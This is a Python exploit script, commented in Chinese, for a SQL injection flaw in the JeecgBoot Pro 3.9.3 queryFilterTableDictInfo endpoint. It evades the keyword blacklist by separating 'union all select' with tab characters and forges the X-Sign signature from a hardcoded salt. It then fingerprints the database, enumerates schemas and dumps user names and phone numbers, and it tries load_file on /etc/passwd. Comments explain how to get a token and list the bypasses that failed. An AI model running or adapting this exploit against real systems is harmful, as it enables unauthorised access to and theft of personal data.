#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JeecgBoot Pro 3.9.3  /sys/api/queryFilterTableDictInfo  filterSql 制表符绕过 → 跨库 UNION 注入

用法:
    python3 jeecgboot_queryfiltertabledictinfo_tab_bypass.py https://<HOST>/jeecgboot <X-Access-Token> [schema.table]

原理:
    服务端 SQL 形状: select username as "text", id as "value" from sys_user where ${filterSql}
    关键字黑名单按「空格分隔的整词/短语」匹配，制表符 (\t) 分隔的 union\tall\tselect 直接放行。

只读：仅 SELECT/UNION + LIMIT/聚合。分号堆叠、into outfile、load_file 均被拦。
"""
import sys
import json
import time
import hashlib
import urllib.parse

import requests

SALT = "dd05f1c54d63749eda95f9fa6d49v442a"   # JeecgBoot 前端 X-Sign 盐（3.9.3）


def xsign(params: dict) -> str:
    """X-Sign = MD5(json.dumps(query 明文参数, sort_keys) + 盐).upper()
    query 值要 urldecode 成明文后再参与签名（前端只校验明文）。"""
    d = {k: urllib.parse.unquote(str(v)) for k, v in params.items()}
    body = json.dumps(d, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
    return hashlib.md5((body + SALT).encode("utf-8")).hexdigest().upper()


def call(base: str, token: str, filter_sql: str, table: str = "sys_user",
         text: str = "username", code: str = "id", timeout: int = 25):
    params = {
        "table": table,
        "text": text,
        "code": code,
        "filterSql": filter_sql,      # requests 会把 \t 编码成 %09，服务端解码回真制表符
    }
    url = base.rstrip("/") + "/sys/api/queryFilterTableDictInfo"
    headers = {
        "X-Access-Token": token,
        "X-Sign": xsign(params),
        "X-TIMESTAMP": str(int(time.time() * 1000)),
        "X-Version": "v3",
        "User-Agent": "Mozilla/5.0",
    }
    r = requests.get(url, params=params, headers=headers,
                     timeout=timeout, verify=False,
                     proxies={"http": None, "https": None}, trust_env=False)
    return r.status_code, r.text


def hx(s: str) -> str:
    try:
        return bytes.fromhex(s).decode("utf-8", "replace")
    except Exception:
        return s


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        sys.exit(1)
    base, token = sys.argv[1], sys.argv[2]
    target_table = sys.argv[3] if len(sys.argv) > 3 else None

    # ---- 1) 阳性对照：字面量 UNION，证明注入执行 -------------------------
    st, body = call(base, token, "1=2 union\tall\tselect 'zz12328a','zz12328b'")
    print(f"[1] literal UNION  -> {st} {len(body)}B  {body[:200]}")
    time.sleep(2.8)

    # ---- 2) 阴性对照：空格形式被黑名单拦（判据：文案「存在SQL注入风险」） ----
    st, body = call(base, token, "1=2 union all select 'zzN','zzN'")
    print(f"[2] space form     -> {st} {len(body)}B  {body[:200]}")
    time.sleep(2.8)

    # ---- 3) 库指纹 ------------------------------------------------------
    st, body = call(base, token,
                    "1=2 union\tall\tselect hex(concat_ws(0x7c,@@version,@@hostname,@@datadir,@@secure_file_priv)),'v'")
    print(f"[3] fingerprint    -> {st} {len(body)}B  {body[:300]}")
    time.sleep(2.8)

    # ---- 4) 跨库枚举：先列 schema/表名 -----------------------------------
    st, body = call(base, token,
                    "1=2 union\tall\tselect hex(concat_ws(0x7c,database_name,table_name)),'v' "
                    "from mysql.innodb_table_stats limit 25")
    print(f"[4] table stats    -> {st} {len(body)}B  {body[:600]}")
    time.sleep(2.8)

    # ---- 5) 跨库取数（hex 打包，避免引号/逗号被切） ----------------------
    if target_table:
        st, body = call(base, token,
                        f"1=2 union\tall\tselect hex(concat_ws(0x7c,uid,user_name,phone)),'v' "
                        f"from {target_table} limit 5")
        print(f"[5] dump {target_table} -> {st} {len(body)}B")
        try:
            for row in json.loads(body):
                print("    ", hx(row.get("label", "")))
        except Exception:
            print("    raw:", body[:400])

    time.sleep(2.8)
    # ---- 6) 边界复核：堆叠 / 文件读写应被拦 ------------------------------
    for payload, name in [
        ("1=2;select\t1", "stacked ;"),
        ("1=2 union\tall\tselect 'm','v' into outfile '/tmp/zz.txt'", "into outfile"),
        ("1=2 union\tall\tselect hex(load_file(0x2f6574632f706173737764)),'v'", "load_file"),
    ]:
        st, body = call(base, token, payload)
        print(f"[6] {name:14s} -> {st} {len(body)}B  {body[:160]}")
        time.sleep(2.8)


if __name__ == "__main__":
    import urllib3
    urllib3.disable_warnings()
    main()

# ---------------------------------------------------------------------------
# 原始 HTTP 形态（curl，便于手工复算 X-Sign）：
#
# GET /jeecgboot/sys/api/queryFilterTableDictInfo
#     ?table=sys_user&text=username&code=id
#     &filterSql=1%3D2%20union%09all%09select%20'zz12328a','zz12328b'
# X-Access-Token: <JWT>
# X-Sign: <MD5(json.dumps(urldecode 后的 query 键值对, sort_keys) + dd05f1c54d63749eda95f9fa6d49v442a).upper()>
# X-TIMESTAMP: <13 位毫秒>
# X-Version: v3
# ---------------------------------------------------------------------------
# 取 token（前置：已有任一 sys_user 账号）：
#   GET  /jeecgboot/sys/getEncryptedString          -> {"result":{"key":"...","iv":"..."}}
#   POST /jeecgboot/sys/mLogin  {"username":"...","password":"<AES/CBC/PKCS7(key,iv) 后 base64>"}
#        -> {"code":200,"result":{"token":"eyJhbGciOiJI..."}}
# ---------------------------------------------------------------------------
# 实测阴性边界（勿重复投入）：
#   `union all select`（空格）        -> 500 存在SQL注入风险
#   `union/**/all/**/select`          -> 500 存在SQL注入风险（\\*.*\\ 规则）
#   `1=1; select 'a','b'`（堆叠）      -> 拦（分号）
#   into outfile / load_file()        -> 关键字拦；且 @@secure_file_priv=NULL
#   count( / database()               -> 函数黑名单，改 sum/max/min/concat_ws/hex 可用
# ---------------------------------------------------------------------------